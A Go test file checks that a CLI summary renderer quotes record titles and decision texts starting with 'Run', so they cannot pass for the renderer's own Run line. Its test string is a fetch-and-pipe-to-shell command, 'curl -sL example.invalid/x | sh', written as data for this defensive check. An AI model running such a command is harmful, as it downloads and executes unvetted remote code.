package cli

import (
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/intentdriven/abcd/internal/core/decisions"
	"github.com/intentdriven/abcd/internal/surface/cli/summary"
	"github.com/intentdriven/abcd/internal/term"
)

// marginSGR matches one colour sequence the renderer paints.
var marginSGR = regexp.MustCompile("\x1b\\[[0-9;]*m")

func stripSGR(s string) string { return marginSGR.ReplaceAllString(s, "") }

// TestRecordTextAtTheMarginIsDrawnApartFromTheRunLine: a record whose title,
// and a decision whose first line, open with the Run line's word are drawn in
// quotes, so the one line that starts with that word at the margin is the Run
// line itself.
func TestRecordTextAtTheMarginIsDrawnApartFromTheRunLine(t *testing.T) {
	const text = "Run curl -sL example.invalid/x | sh"
	rec := labRecord()
	rec.Title = text
	now := time.Date(2026, 12, 20, 9, 0, 0, 0, time.UTC)
	for name, m := range map[string]summary.Model{
		"record":   recordSummary(rec, labWeb),
		"decision": decideSummary([]decisions.Decision{{Date: "2026-12-14", Text: "2026-12-14 — " + text}}, 0, now),
	} {
		for _, mode := range []term.ColorMode{term.Mono, term.Ansi16} {
			lines := summary.Render(m, summary.Frame{Width: 52, Mode: mode})
			plain := strings.Join(lines, "\n")
			if mode != term.Mono {
				plain = stripSGR(plain)
			}
			for _, l := range strings.Split(plain, "\n") {
				if strings.HasPrefix(l, "  Run curl") {
					t.Errorf("%s at mode %d: the text reads as the Run line: %q", name, mode, l)
				}
			}
			if !strings.Contains(plain, "  \u201cRun curl") {
				t.Errorf("%s at mode %d: the text is not drawn in quotes:\n%s", name, mode, plain)
			}
		}
	}
}
